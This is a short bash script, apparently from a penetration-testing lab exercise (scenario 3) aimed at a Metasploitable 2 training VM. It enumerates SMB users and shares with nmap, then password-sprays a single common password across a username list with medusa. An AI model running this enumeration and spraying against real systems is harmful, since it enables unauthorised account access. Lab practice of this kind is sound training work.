#!/usr/bin/env bash
# Cenário 3: enumeração SMB + password spraying (1 senha x vários usuários)
set -euo pipefail
: "${TARGET:?Defina TARGET com o IP do Metasploitable 2}"
nmap --script smb-enum-users,smb-enum-shares -p 445 "$TARGET"
medusa -h "$TARGET" -U wordlists/users.txt -p 'SenhaComum123' -M smbnt -t 2
